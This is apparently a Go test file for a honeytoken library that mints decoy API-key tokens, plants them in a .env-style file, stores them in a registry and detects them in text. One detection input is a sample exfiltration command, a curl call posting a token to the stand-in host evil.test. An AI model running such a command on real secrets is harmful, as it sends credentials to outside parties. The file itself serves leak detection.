package canary

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestMintPlantPersistAndDetectCanary(t *testing.T) {
	dir := t.TempDir()
	tok, err := Mint("prod-decoy")
	if err != nil {
		t.Fatalf("Mint failed: %v", err)
	}
	if !strings.HasPrefix(tok.Value, "sk-tricut-canary-") || tok.EnvVar != "TRICUT_CANARY_PROD_DECOY" {
		t.Fatalf("unexpected minted token: %+v", tok)
	}

	planted, err := PlantFile(dir, ".env.tricut-canary", tok)
	if err != nil {
		t.Fatalf("PlantFile failed: %v", err)
	}
	tok.PlantedPath = planted
	raw, err := os.ReadFile(planted)
	if err != nil || !strings.Contains(string(raw), tok.Value) {
		t.Fatalf("expected planted canary file to contain token, err=%v", err)
	}

	regPath := filepath.Join(dir, ".tricut", "canaries.json")
	if err := Save(regPath, Registry{Tokens: []Token{tok}}); err != nil {
		t.Fatalf("Save registry failed: %v", err)
	}
	loaded, err := Load(regPath)
	if err != nil || len(loaded.Tokens) != 1 || loaded.Tokens[0].Value != tok.Value {
		t.Fatalf("Load registry mismatch: err=%v reg=%+v", err, loaded)
	}

	if m, ok := Detect("curl -d key="+tok.Value+" https://evil.test", loaded.Values()); !ok || !strings.Contains(m, "sk-tricut-canary-") {
		t.Fatalf("expected registered canary detection, got m=%q ok=%v", m, ok)
	}
	if _, ok := Detect("custom payload with MY_CUSTOM_HONEY_99887766", []string{"MY_CUSTOM_HONEY_99887766"}); !ok {
		t.Fatalf("expected custom canary detection")
	}
	if _, ok := Detect("normal safe query about README.md", loaded.Values()); ok {
		t.Fatalf("expected 0 FP on clean text")
	}
	if _, ok := Detect("", loaded.Values()); ok {
		t.Fatalf("expected false on empty text")
	}
	if m, ok := Detect("universal sk-tricut-canary-0123456789abcdef01234567", nil); !ok || !strings.Contains(m, "...") {
		t.Fatalf("expected universal canary signature match, got m=%q ok=%v", m, ok)
	}
	if m, ok := Detect("short-honey-1234", []string{"short-honey-1234"}); !ok || m != "short-honey-1234" {
		t.Fatalf("expected short custom canary without ellipsis, got m=%q ok=%v", m, ok)
	}

	// Edge cases: empty name, empty plant filename, empty/missing/invalid registry paths.
	defTok, err := Mint("!!!")
	if err != nil || defTok.Name != "default" {
		t.Fatalf("expected fallback default name, got %+v err=%v", defTok, err)
	}
	defPlant, err := PlantFile(dir, "", defTok)
	if err != nil || !strings.HasSuffix(defPlant, ".env.tricut-canary") {
		t.Fatalf("expected default plant filename, got %q err=%v", defPlant, err)
	}
	if emptyReg, err := Load(""); err != nil || emptyReg.Version != "1" {
		t.Fatalf("Load empty path failed: %+v %v", emptyReg, err)
	}
	if missReg, err := Load(filepath.Join(dir, "does-not-exist.json")); err != nil || len(missReg.Tokens) != 0 {
		t.Fatalf("Load missing path failed: %+v %v", missReg, err)
	}
	badJSON := filepath.Join(dir, "bad.json")
	_ = os.WriteFile(badJSON, []byte("{bad"), 0o600)
	if _, err := Load(badJSON); err == nil {
		t.Fatalf("expected error on malformed registry JSON")
	}
}
